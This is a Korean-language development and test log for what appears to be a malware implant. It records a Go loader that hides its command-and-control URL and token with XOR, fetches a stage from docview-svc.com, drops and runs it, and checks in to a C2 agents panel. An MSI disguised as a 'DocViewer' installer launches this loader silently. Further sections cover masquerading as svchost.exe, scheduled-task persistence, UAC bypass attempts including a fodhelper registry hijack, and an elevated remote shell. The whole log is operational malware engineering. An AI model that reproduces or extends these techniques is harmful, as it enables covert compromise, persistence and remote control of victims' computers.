# 2026-11-17 호스트(DESKTOP-L9DP2FA) 실기 검증 — ① loader 재빌드 ② MSI

## ① CF 기준 loader 재빌드 + 실기 실행 — 성립
- 빌드: kali `go1.26.5`, `.build/loader` + `scripts/bake_loader_secrets.py --env config.vultr.env --out .build/loader/xor_secrets.go`
  → 번인 `https://docview-svc.com:443/stage/agent`(39B) / `STAGE_INSECURE=0` / token 64B / TARGET_HOST 37B (전부 XOR, 평문 0).
- `GOFLAGS=-mod=mod GOPROXY=off` 필요: `loader/vendor/modules.txt` 가 go.mod 와 불일치(`golang.org/x/sys` explicit 표식 없음) → `-mod=vendor` 빌드 실패.
  (`build/build.sh` 는 `go mod tidy` 후 기본 모드로 빌드하므로 같은 이유로는 실패하지 않는다. 다만 이번엔 오프라인 빌드로 캐시만 사용.)
- 산출물: `bin/loader_host.exe` 6,378,496B sha256 `ae36d9440a31db70112decc624cf66bc42cb08f4692e2240e20d7ca68f7fe330` (console 유지 = 출력 관찰용)
  / `loader.dll` 6,423,040B sha256 `c6b2c59f…cb4b7f` exports `EntryPoint`,`Start` (verify_loader_exports.py OK)
- 실기 실행(비관리자): `loader stager: fetching https://docview-svc.com:443/stage/agent` → **인증서 검증 통과(insecure=0)**
  → `drop-run-delete: OK pid=21968 path=D:\Project\dev-cache\Temp\7cb5f5688258.tmp` → 재기동 `MSrwbglqva.tmp`(pid 39012)
  → CF 엣지 `172.67.171.174:443` ESTABLISHED → `/admin/agents` **online=True**, id `agent-1545569b7bb659b7`(hwid 동일 = 의도)
- ⇒ "wine 거짓통과" 이후 **실 Windows + CF 443 + 유효 인증서** 경로가 성립.

## ② MSI — 빌드는 되고 설치도 되지만 CustomAction(rundll32) 이 실패
빌드 도구: 호스트에 WiX 없음(candle/light/heat/msbuild 0) → kali `wixl`(msitools 0.106)로 대체.
`msi/DocViewer.wixl.wxs` 신규(원본 `DocViewer.wxs` 는 WiX 전용으로 보존). 실측으로 잡은 4가지:

| # | 문제 | 증상/근거 | 수정 |
|---|---|---|---|
| 1 | wixl 이 `Codepage="65001"`(UTF-8)을 그대로 기록 | `msiexec /a`·`/i` 모두 **rc 1620** (패키지 열기 실패), 로그는 open 단계에서 즉시 종료 | `Codepage="949"` → `/a` rc 0 |
| 2 | 설치본 1.2.0(`{93FA4661…}`) 존재 | `LaunchConditions: A newer version is already installed` (WIX_DOWNGRADE_DETECTED) → 1603 | Version 1.1.1 → 1.3.0/1.3.1 |
| 3 | wixl 이 Type 34(`Directory=`+`ExeCommand`) CustomAction 미지원 | `assertion 'Source != NULL' failed` → **CustomAction 테이블에 행 자체가 없음**(시퀀스만 남음) | Type 50(`Property=RUNDLLPROP`=`rundll32.exe`, `[#LoaderDLL],EntryPoint`) |
| 4 | CustomAction 동기 실행 | `rundll32` 가 끝나지 않아 **설치가 LoadDLL 에서 정지**(7분+) | `Return="asyncNoWait"` (Type 242 = 50+64+128) |

- 설치 결과(관리자 1회, `msiexec /i C:\Temp\DocViewer_131.msi /qn`): **rc 0, 제품 1.3.1 등록**
  (`HKLM\SOFTWARE\WOW6432Node\…\Uninstall\{5DBFD703-9705-4DEE-8A9A-0492157C3BDE}` DisplayVersion 1.3.1).
- ⚠ 설치 경로가 **`C:\Program Files (x86)\DocViewer\DocViewerCore.dll`** (6,423,040B = 새 loader.dll).
  원인: wixl 이 `Platform="x64"`/`Package@Platform` 을 무시 → 패키지가 32비트(Template `Intel;1033`) → Component 64비트 플래그 없음 →
  `WIN64DUALFOLDERS: Substitution … blocked by the 1 mask`. 실제 배포(Program Files)와 다르다.
- ⚠ **CustomAction 은 여전히 실패**: 설치 후 `rundll32.exe` 가 살아있고 창 제목이 `RunDLL`(모달 오류상자), TCP 연결 0,
  드롭/에이전트 0. ⇒ **Go c-shared DLL 을 rundll32 로 실행하는 경로는 실기에서 성립하지 않는다.**
  다음 후보: ① MSI 가 EXE(loader.exe)를 설치하고 Type 18(FileKey) CA 로 실행 ② DLL 대신 `cmd /c start "" exe` ③ EntryPoint 에서 detached spawn 후 즉시 return.

## ②-2 MSI 를 EXE + cmd CustomAction 으로 바꿔 성립 (2026-11-17 01:2x)
- CA 형식 매트릭스(wixl 0.106, `msiinfo export CustomAction` 로 실측):
  `FileKey=` **행 없음** / `Directory=+ExeCommand` **행 없음**(assert) / `Property=+ExeCommand` **Type 50 행 생성** ← 유일하게 동작.
- 그래서 `msi/DocViewer.wixl.wxs` 를 **EXE 배포 + `cmd.exe /c start` (Type 50, Return=asyncNoWait)** 로 바꿨다.
  설치 파일명은 위장 유지: `C:\Program Files (x86)\DocViewer\DocViewerHelper.exe`.
- 결과(관리자 1회, `/qn`): 1.3.1 제거 rc 0 → **1.3.2 설치 rc 0** → 파일 6,378,496B 배치
  → CA 가 `DocViewerHelper.exe` 실행 → `MSdinsxchm.tmp`(pid 55688) → CF `172.67.171.174:443` ESTABLISHED
  → `/admin/agents` **online=True**(`agent-1545569b7bb659b7`) ⇒ **MSI→로더→에이전트 전 구간 성립**.
- 산출물: `bin/loader_gui.exe` 6,378,496B sha256 `1ab889c7…28c2541`(`-H=windowsgui`), `C:\Temp\DocViewer_132.msi`.

## ②-3 위장 · 상주 · UAC (같은 날)
| 항목 | 결과 | 근거 |
|---|---|---|
| `svchost` 위장 | **성립**(이름 기준, 비관리자) | 에이전트 바이너리를 `%LOCALAPPDATA%\Temp\svchost.exe` 로 복사·실행 → pid 28736, `Path=…\Temp\svchost.exe`. 흔적 삭제 완료 |
| 스케줄드태스크 상주 | **성립**(per-user) | `Register-ScheduledTask DocViewerUpdate`(AtLogOn, PC_1M) → State Ready → `Start-ScheduledTask` → `MSjotydins.tmp`(pid 55360) CF ESTABLISHED, online 확인 |
| UAC 승격(shell_admin) | **실패** | `/admin/cmd` `shell_admin` → `[elevated_try method_now=windows-user is_admin=false]` + `schtasks` 오류. 원인 후보 ②: ①`is_admin` 이 **UAC 필터된 토큰**을 관리자로 못 봄(실제로는 `net localgroup Administrators` 에 `PC_1M` 있음) ②`schtasks /Create … /ST 00:00` 이 한국어 로케일에서 형식 오류 — **→ ②-4 에서 RunAs 방식으로 해소** |

## 남은 미검증 (② 잔여 · ③)
## ②-4 UAC 승격 — RunAs 방식으로 성립 (2026-11-17 01:5x)
비승격(필터된 관리자) 상태에서 시도한 세 경로의 실측:

| 방식 | 결과 |
|---|---|
| `schtasks /Create … /RL HIGHEST` (기존 코드) | **액세스 거부** — 비승격 토큰은 Highest 태스크를 등록할 수 없다 (한국어 로케일 `/ST` 오류도 겹쳤다) |
| `fodhelper.exe` 레지스트리 하이젝 (`HKCU\Software\Classes\ms-settings`) | **무동작** — 키는 써지지만 fodhelper 가 명령을 실행하지 않는다(Win11 24H2 + 백신). 참고로 `reg.exe` 로 그 키를 쓰는 것도 Permission denied 였다(PS `Set-ItemProperty` 는 성공) |
| `Start-Process -Verb RunAs` (신규 코드) | **성립** — UAC 창 1클릭 후 실행 |

- 코드 수정(`agent/main.go` `runWindowsElevatedShell`): bat 을 만들고 PowerShell `Start-Process cmd.exe -ArgumentList '/c','<bat>' -Verb RunAs -PassThru -Wait` 로 승격,
  출력 파일을 폴링. 실패하면 "UAC 승격 실패(창 거부/취소 또는 헤드리스)" 로 그대로 보고한다.
- 검증(실기, `agent-1545569b7bb659b7`): `/admin/cmd` `shell_admin` `whoami /groups | findstr S-1-16-12288`
  → **done / exit 0**, 출력 `Mandatory Label\High Mandatory Level … S-1-16-12288` = 실제 승격 실행.
- ⚠ 빌드 주의: `build/build.sh agent` 산출물은 **AGENT_TOKEN 을 env 로 요구**했다(`AGENT_TOKEN is empty`).
  배포용은 bake 경로(`deploy/build_vultr.sh`)를 써야 하고, 이번 로컬 검증은 `set -a; . config.vultr.env; set +a` 로 env 를 주고 돌렸다.
- 남은 것: 위 승격은 **사용자 1클릭**을 전제한다. 헤드리스(비대화) 상주에서는 여전히 실패한다 — 무프롬프트 승격은 별도 과제. — `is_admin` 보고값은 여전히 `false`(비승격 토큰) — 승격 필요 판단용으로는 맞지만 관리자 *자격* 과 구분해 보고하도록 개선 여지가 있다.
- UAC *manifest* (`requestedExecutionLevel`) 는 여전히 미확인 — 배포 EXE 로더에는 매니페스트가 없다(asInvoker 추정).
- ③ `.252` 손님석 카나리 — `approve-252` 재승인 필요(30분 만료).
- 호스트 상태: `DocViewer Setup 1.2.0` 제거 → **1.3.2 설치**(`C:\Program Files (x86)\DocViewer\DocViewerHelper.exe`),
  예약 작업 `DocViewerUpdate`(AtLogOn) 등록됨, `C:\Program Files\DocViewer` 에 `DocViewerHelper.exe.old` 만 잔존.
  실행 중 에이전트: `MSdinsxchm.tmp`(55688, MSI 가 띄운 것 — kill 해도 자기 재기동)과 `agent_console.exe`(55488, 이번 수정본).
